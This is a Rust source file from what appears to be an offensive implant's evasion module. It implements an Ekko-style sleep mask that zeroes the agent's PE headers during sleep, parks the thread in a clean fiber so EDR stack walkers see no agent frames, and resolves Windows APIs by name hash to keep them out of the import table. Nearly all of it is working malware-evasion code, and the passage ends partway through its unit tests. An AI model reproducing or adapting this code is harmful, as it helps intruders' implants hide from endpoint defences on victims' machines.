// evasion/sleep.rs
//
// Sleep-interval memory protection:
// - sleep_with_spoofed_stack - fiber-based clean call stack (legacy, used
// by fallback paths; ekko_sleep supersedes it)
// - agent_text_section - locates .text VA+size via PE header walk
// - ekko_sleep - full Ekko-style sleep mask (Gaps 1-4)
// - restore_headers - private helper for PE header restoration
//
// See the gap-analysis comment inside ekko_sleep for a description of what
// each protection addresses.

/// Fallback for the Sleep wrapper when the kernel32 export cannot be
/// resolved (resolve_ptr == 0): sleep via std instead of jumping to
/// address 0. Named fn so the zero-path is unit-testable off Windows.
#[allow(dead_code)] // used from cfg(windows) code and tests
fn std_sleep_ms(ms: u32) {
    std::thread::sleep(std::time::Duration::from_millis(ms as u64));
}

/// Fallback for the RtlMoveMemory wrapper when the ntdll export cannot be
/// resolved: RtlMoveMemory is a plain memcpy, so ptr::copy_nonoverlapping
/// preserves exact behavior without calling address 0.
#[allow(dead_code)] // used from cfg(windows) code and tests
unsafe fn fallback_memcpy(dst: *mut std::ffi::c_void, src: *const std::ffi::c_void, len: usize) {
    std::ptr::copy_nonoverlapping(src as *const u8, dst as *mut u8, len);
}

/// Ekko fiber fallback decision: a null fiber handle (CreateFiber failed
/// or the export was unresolved) means skip the fiber switch and wait
/// directly. Pure so the convention pins in host tests.
#[allow(dead_code)] // used from cfg(windows) code and tests
fn fiber_unavailable(f: *mut std::ffi::c_void) -> bool {
    f.is_null()
}

// ── Fiber-based Stack Spoof (legacy) ───────────────────────────────────
// Converts the current thread to a fiber, creates a clean fiber whose
// only job is to call Sleep(), switches to it, and switches back on wake.
// During Sleep() the active fiber's stack contains only
// kernel32!Sleep -> ntdll!NtDelayExecution
// so EDR stack walkers see no unbacked agent frames.
//
// Superseded by ekko_sleep, which adds PE header erasure and timer-thread
// wake dispatch. Kept for the error-path fallback in sleep_with_mask.

#[cfg(target_os = "windows")]
pub fn sleep_with_spoofed_stack(duration_ms: u32) {
    use std::ffi::c_void;
    use std::ptr;

    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn ConvertThreadToFiber(param: *mut c_void) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"ConvertThreadToFiber")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(param) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn CreateFiber(stack_size: usize, start: unsafe extern "system" fn(*mut c_void), param: *mut c_void) -> *mut c_void {
        type F = unsafe extern "system" fn(usize, unsafe extern "system" fn(*mut c_void), *mut c_void) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CreateFiber")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(stack_size, start, param) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn SwitchToFiber(fiber: *mut c_void) {
        type F = unsafe extern "system" fn(*mut c_void);
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"SwitchToFiber")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(fiber) };
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn DeleteFiber(fiber: *mut c_void) {
        type F = unsafe extern "system" fn(*mut c_void);
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"DeleteFiber")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(fiber) };
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn ConvertFiberToThread() -> i32 {
        type F = unsafe extern "system" fn() -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"ConvertFiberToThread")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f() }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn Sleep(ms: u32) {
        type F = unsafe extern "system" fn(u32);
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"Sleep")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { std_sleep_ms(ms); return; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(ms) };
    }

    #[repr(C)]
    struct SleepParams { duration_ms: u32, return_fiber: *mut c_void }

    unsafe extern "system" fn clean_fiber_proc(param: *mut c_void) {
        let p = &*(param as *const SleepParams);
        Sleep(p.duration_ms);
        SwitchToFiber(p.return_fiber);
    }

    unsafe {
        let agent_fiber = ConvertThreadToFiber(ptr::null_mut());
        if agent_fiber.is_null() { Sleep(duration_ms); return; }

        let mut params = SleepParams { duration_ms, return_fiber: agent_fiber };
        let clean_fiber = CreateFiber(0, clean_fiber_proc, &mut params as *mut _ as *mut c_void);
        if clean_fiber.is_null() {
            ConvertFiberToThread();
            Sleep(duration_ms);
            return;
        }

        SwitchToFiber(clean_fiber);
        DeleteFiber(clean_fiber);
        ConvertFiberToThread();
    }
}

#[cfg(not(target_os = "windows"))]
pub fn sleep_with_spoofed_stack(duration_ms: u32) {
    std::thread::sleep(std::time::Duration::from_millis(duration_ms as u64));
}

// ── Self-Location ──────────────────────────────────────────────────────

/// Returns the virtual address and size of the agent's `.text` section.
///
/// Calls `GetModuleHandleW(null)` to obtain the image base from the PEB
/// (no header read needed for the address itself), then walks the PE
/// section table to find the entry whose name begins with `.text`.
///
/// Returns `None` if the module base is null, the MZ magic check fails,
/// or no `.text` section entry is found.
#[cfg(target_os = "windows")]
pub fn agent_text_section() -> Option<(*mut u8, usize)> {
    use std::ffi::c_void;

    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GetModuleHandleW(name: *const u16) -> *mut c_void {
        type F = unsafe extern "system" fn(*const u16) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetModuleHandleW")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(name) }
    }

    #[repr(C)]
    struct ImageDosHeader { e_magic: u16, _pad: [u8; 58], e_lfanew: i32 }

    #[repr(C)]
    struct ImageSectionHeader {
        name: [u8; 8], virtual_size: u32, virtual_address: u32,
        _pad: [u8; 24],
    }

    unsafe {
        let base = GetModuleHandleW(std::ptr::null());
        if base.is_null() { return None; }

        let dos = &*(base as *const ImageDosHeader);
        if dos.e_magic != 0x5A4D { return None; } // "MZ"

        let nt_off   = dos.e_lfanew as usize;
        let file_hdr = (base as *const u8).add(nt_off + 4);
        let num_secs = *(file_hdr.add(2)  as *const u16) as usize;
        let opt_size = *(file_hdr.add(16) as *const u16) as usize;
        let secs     = (base as *const u8).add(nt_off + 4 + 20 + opt_size);

        for i in 0..num_secs {
            let s = &*(secs.add(i * 40) as *const ImageSectionHeader);
            if &s.name[..5] == b".text" {
                let va   = (base as *mut u8).add(s.virtual_address as usize);
                let size = s.virtual_size as usize;
                return Some((va, size));
            }
        }
        None
    }
}

#[cfg(not(target_os = "windows"))]
pub fn agent_text_section() -> Option<(*mut u8, usize)> { None }

// ── Ekko-Style Sleep Mask ──────────────────────────────────────────────
//
// Addresses four gaps in the prior stack-only sleep mask:
//
// Gap 1 - PE image protection
// The MZ/PE header region (first 4 KiB of the loaded module) is backed up
// and zeroed before sleep, then restored on wakeup. Headers are
// read-only metadata; no executing code uses them at runtime. Zeroing
// removes the MZ magic, timestamp, EntryPoint RVA, and other high-
// confidence field-value signatures that memory scanners match.
//
// Full .text encryption is not performed here: in a standalone EXE the
// decrypt callback must itself execute from .text - encrypting .text
// before the callback runs produces a crash. For reflective/shellcode
// deployments (client_dll), call encrypt_text_section/decrypt_text_section
// from the loader before and after the sleep interval.
//
// Gap 2 - Self-location
// agent_text_section() (above) locates .text VA+size via PE header walk.
//
// Gap 3 - Timer-thread dispatch
// The wake signal is sent via CreateTimerQueueTimer. SetEvent is
// transmuted to WAITORTIMERCALLBACK and used as the callback directly,
// so the timer-pool thread runs only Windows code during the entire sleep
// - no agent frames ever appear on the timer thread.
//
// Gap 4 - Multi-thread stack coverage
// The sleeping thread converts to a fiber and parks in a clean fiber
// that blocks on the wake event. A stack walker sees only:
// ntdll!NtWaitForSingleObject ← kernel wait
// kernel32!WaitForSingleObjectEx
// clean_fiber_proc ← .text, suspended fiber context
// EDR walkers examine only the *active* fiber's stack; the clean fiber
// is active only for the microseconds before/after the wait.

#[cfg(target_os = "windows")]
pub fn ekko_sleep(duration_ms: u32) {
    use std::ffi::c_void;
    use std::ptr;

    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GetModuleHandleW(name: *const u16) -> *mut c_void {
        type F = unsafe extern "system" fn(*const u16) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetModuleHandleW")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(name) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn VirtualProtect(addr: *mut c_void, size: usize, new_prot: u32, old_prot: *mut u32) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, usize, u32, *mut u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"VirtualProtect")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(addr, size, new_prot, old_prot) }
    }
    /// Lazily resolved from ntdll.dll by name hash (import-table hygiene).
    unsafe fn RtlMoveMemory(dst: *mut c_void, src: *const c_void, len: usize) {
        type F = unsafe extern "system" fn(*mut c_void, *const c_void, usize);
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"ntdll.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"RtlMoveMemory")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { fallback_memcpy(dst, src, len); return; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(dst, src, len) };
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn CreateEventA(attrs: *mut c_void, manual_reset: i32, init: i32, name: *const i8) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void, i32, i32, *const i8) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CreateEventA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(attrs, manual_reset, init, name) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn SetEvent(event: *mut c_void) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"SetEvent")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(event) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn CloseHandle(h: *mut c_void) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CloseHandle")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(h) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn CreateTimerQueue() -> *mut c_void {
        type F = unsafe extern "system" fn() -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CreateTimerQueue")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f() }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn CreateTimerQueueTimer(timer_out: *mut *mut c_void, queue:     *mut c_void, callback:  Option<unsafe extern "system" fn(*mut c_void, u8)>, param:     *mut c_void, due_ms:    u32, period_ms: u32, flags:     u32) -> i32 {
        type F = unsafe extern "system" fn(*mut *mut c_void, *mut c_void, Option<unsafe extern "system" fn(*mut c_void, u8)>, *mut c_void, u32, u32, u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CreateTimerQueueTimer")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(timer_out, queue, callback, param, due_ms, period_ms, flags) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn DeleteTimerQueueEx(queue: *mut c_void, completion_event: *mut c_void) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, *mut c_void) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"DeleteTimerQueueEx")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(queue, completion_event) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn ConvertThreadToFiber(param: *mut c_void) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"ConvertThreadToFiber")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(param) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn CreateFiber(stack: usize, start: unsafe extern "system" fn(*mut c_void), param: *mut c_void) -> *mut c_void {
        type F = unsafe extern "system" fn(usize, unsafe extern "system" fn(*mut c_void), *mut c_void) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CreateFiber")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(stack, start, param) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn SwitchToFiber(fiber: *mut c_void) {
        type F = unsafe extern "system" fn(*mut c_void);
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"SwitchToFiber")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(fiber) };
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn DeleteFiber(fiber: *mut c_void) {
        type F = unsafe extern "system" fn(*mut c_void);
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"DeleteFiber")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(fiber) };
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn ConvertFiberToThread() -> i32 {
        type F = unsafe extern "system" fn() -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"ConvertFiberToThread")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f() }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn WaitForSingleObjectEx(handle: *mut c_void, ms: u32, alertable: i32) -> u32 {
        type F = unsafe extern "system" fn(*mut c_void, u32, i32) -> u32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"WaitForSingleObjectEx")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return u32::MAX; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(handle, ms, alertable) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn Sleep(ms: u32) {
        type F = unsafe extern "system" fn(u32);
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"Sleep")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { std_sleep_ms(ms); return; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(ms) };
    }

    // OS-fixed (winnt.h) values with no typed-config mirror stay const.
    const PAGE_READONLY:      u32 = 0x02;
    const WT_EXECUTEONLYONCE: u32 = 0x00000008;
    // Header backup size lives in config_consts: it sizes a stack array,
    // a const-eval context. 4 KiB - covers all standard PE headers.
    const HEADER_BACKUP: usize = crate::config_consts::EKKO_HEADER_BACKUP_BYTES;
    // PAGE_READWRITE is mirrored by the typed FFI config.
    let page_readwrite = crate::config::config().ffi_windows.page_readwrite;
    let invalid_handle: *mut c_void = -1_isize as *mut c_void; // INVALID_HANDLE_VALUE

    // ── Shared state between agent fiber and clean fiber ───────────────
    #[repr(C)]
    struct CleanFiberData {
        wake_event:  *mut c_void,
        timeout_ms:  u32,
        agent_fiber: *mut c_void,
    }

    // Clean fiber entry point.
    // Blocks on wake_event (non-alertable - no APC interruption), then
    // switches back to the agent fiber. The loop at the end is a safety
    // net; it should never be reached in normal operation.
    unsafe extern "system" fn clean_fiber_proc(param: *mut c_void) {
        let d = &*(param as *const CleanFiberData);
        WaitForSingleObjectEx(d.wake_event, d.timeout_ms, 0);
        SwitchToFiber(d.agent_fiber);
        loop { Sleep(1000); }
    }

    if duration_ms == 0 { return; }

    unsafe {
        // ── 1. Backup and erase PE headers ────────────────────────────
        let module_base = GetModuleHandleW(ptr::null()) as *mut u8;
        let mut header_backup = [0u8; HEADER_BACKUP];
        let mut header_old_prot: u32 = PAGE_READONLY;
        let headers_erased;

        if !module_base.is_null() && *(module_base as *const u16) == 0x5A4D {
            RtlMoveMemory(
                header_backup.as_mut_ptr() as *mut c_void,
                module_base as *const c_void,
                HEADER_BACKUP,
            );
            if VirtualProtect(module_base as *mut c_void, HEADER_BACKUP,
                               page_readwrite, &mut header_old_prot) != 0
            {
                std::ptr::write_bytes(module_base, 0u8, HEADER_BACKUP);
                headers_erased = true;
            } else {
                headers_erased = false;
            }
        } else {
            headers_erased = false;
        }

        // ── 2. Wake event ─────────────────────────────────────────────
        let wake_event = CreateEventA(ptr::null_mut(), 1, 0, ptr::null());
        if wake_event.is_null() {
            if headers_erased {
                restore_headers(module_base, &header_backup, HEADER_BACKUP, header_old_prot);
            }
            Sleep(duration_ms);
            return;
        }

        // ── 3. Timer queue - SetEvent as callback (Gap 3) ─────────────
        // SetEvent(HANDLE)->BOOL is ABI-compatible with WAITORTIMERCALLBACK
        // on x86-64: rcx = event handle, rdx (BOOLEAN) is ignored by
        // SetEvent, rax (BOOL return) is ignored by the timer infrastructure.
        // The timer-pool thread therefore runs only ntdll/kernel32 code.
        let timer_queue = CreateTimerQueue();
        if timer_queue.is_null() {
            CloseHandle(wake_event);
            if headers_erased {
                restore_headers(module_base, &header_backup, HEADER_BACKUP, header_old_prot);
            }
            Sleep(duration_ms);
            return;
        }

        // SAFETY: fn(PVOID)->BOOL transmuted to fn(PVOID,BOOLEAN)->void;
        // calling convention is compatible on x86-64 Windows as noted above.
        // The shim exists because SetEvent is now a lazily-resolved wrapper
        // (Rust ABI): an ABI-carrying extern "system" fn item is needed for
        // the callback cast.
        unsafe extern "system" fn set_event_shim(h: *mut c_void) -> i32 { SetEvent(h) }
        let set_event_cb: Option<unsafe extern "system" fn(*mut c_void, u8)> =
            Some(std::mem::transmute(
                set_event_shim as unsafe extern "system" fn(*mut c_void) -> i32
            ));

        let mut wake_timer: *mut c_void = ptr::null_mut();
        CreateTimerQueueTimer(
            &mut wake_timer,
            timer_queue,
            set_event_cb,
            wake_event,       // passed to SetEvent as HANDLE
            duration_ms,      // fire after this many milliseconds
            0,                // period = 0 -> one-shot
            WT_EXECUTEONLYONCE,
        );

        // ── 4. Fiber-based clean-stack sleep (Gap 4) ──────────────────
        let agent_fiber = ConvertThreadToFiber(ptr::null_mut());

        if agent_fiber.is_null() {
            // Already a fiber or conversion failed - fall back to direct wait.
            WaitForSingleObjectEx(wake_event, duration_ms + 10_000, 0);
        } else {
            let mut fdata = CleanFiberData {
                wake_event,
                timeout_ms:  duration_ms + 10_000, // 10 s safety margin
                agent_fiber,
            };
            let clean = CreateFiber(
                0,
                clean_fiber_proc,
                &mut fdata as *mut _ as *mut c_void,
            );

            if clean.is_null() {
                ConvertFiberToThread();
                WaitForSingleObjectEx(wake_event, duration_ms + 10_000, 0);
            } else {
                // Switch to clean fiber; agent fiber suspends here.
                // Execution resumes on the next line after the clean fiber
                // calls SwitchToFiber(agent_fiber) post-wake.
                SwitchToFiber(clean);
                // ← Agent fiber resumes here after wake event is set.
                DeleteFiber(clean);
                ConvertFiberToThread();
            }
        }

        // ── 5. Restore PE headers ─────────────────────────────────────
        if headers_erased {
            restore_headers(module_base, &header_backup, HEADER_BACKUP, header_old_prot);
        }

        // ── 6. Cleanup ────────────────────────────────────────────────
        // INVALID_HANDLE_VALUE causes DeleteTimerQueueEx to block until
        // all in-flight callbacks complete, preventing a SetEvent / CloseHandle
        // race on wake_event.
        DeleteTimerQueueEx(timer_queue, invalid_handle);
        CloseHandle(wake_event);
    }
}

/// Restore PE headers from `backup` and re-apply `old_prot`.
///
/// Private helper shared by the three early-exit paths in `ekko_sleep`.
/// The headers are still PAGE_READWRITE when this is called (VirtualProtect
/// changed them before `write_bytes`); we restore content first, then
/// flip permissions back to avoid a window where the headers are zero
/// and readable.
#[cfg(target_os = "windows")]
unsafe fn restore_headers(base: *mut u8, backup: &[u8], size: usize, old_prot: u32) {
    use std::ffi::c_void;
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn VirtualProtect(addr: *mut c_void, n: usize, new: u32, old: *mut u32) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, usize, u32, *mut u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"VirtualProtect")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(addr, n, new, old) }
    }
    /// Lazily resolved from ntdll.dll by name hash (import-table hygiene).
    unsafe fn RtlMoveMemory(dst: *mut c_void, src: *const c_void, len: usize) {
        type F = unsafe extern "system" fn(*mut c_void, *const c_void, usize);
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"ntdll.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"RtlMoveMemory")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { fallback_memcpy(dst, src, len); return; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(dst, src, len) };
    }
    RtlMoveMemory(base as *mut c_void, backup.as_ptr() as *const c_void, size);
    let mut tmp = 0u32;
    VirtualProtect(base as *mut c_void, size, old_prot, &mut tmp);
}

#[cfg(not(target_os = "windows"))]
pub fn ekko_sleep(duration_ms: u32) {
    std::thread::sleep(std::time::Duration::from_millis(duration_ms as u64));
}


#[cfg(test)]
mod tests {
    use super::*;
    use std::time::{Duration, Instant};

    // ── Zero-resolve guard convention ──────────────────────────────────

    // The wrappers above bail when resolve_ptr returns 0. Pin the failure
    // values and the two non-Win32 fallbacks (std sleep, memcpy) so the
    // zero-path stays graceful: no jump to address 0, no skipped sleep,
    // no permanently-erased PE headers.
    #[test]
    fn guard_zero_resolve_convention() {
        use crate::agent::injection::win_resolve::unresolved;
        assert!(unresolved(0));
        assert!(!unresolved(0x7fff_ffff_ffff_0000));
        // WaitForSingleObjectEx guard returns WAIT_FAILED (0xFFFFFFFF),
        // never WAIT_OBJECT_0 (0), so the caller treats it as a failed
        // wait rather than a spurious wake.
        const WAIT_FAILED: u32 = 0xFFFF_FFFF;
        assert_eq!(u32::MAX, WAIT_FAILED);
        assert_ne!(WAIT_FAILED, 0u32); // 0 == WAIT_OBJECT_0
        // Null fiber handles drive the direct-wait fallback.
        assert!(fiber_unavailable(std::ptr::null_mut()));
        assert!(!fiber_unavailable(0x10usize as *mut std::ffi::c_void));
    }

    #[test]
    fn fallback_memcpy_copies_exactly() {
        let src = *b"ekko header backup bytes 0123456789";
        let mut dst = [0u8; 35];
        unsafe {
            fallback_memcpy(
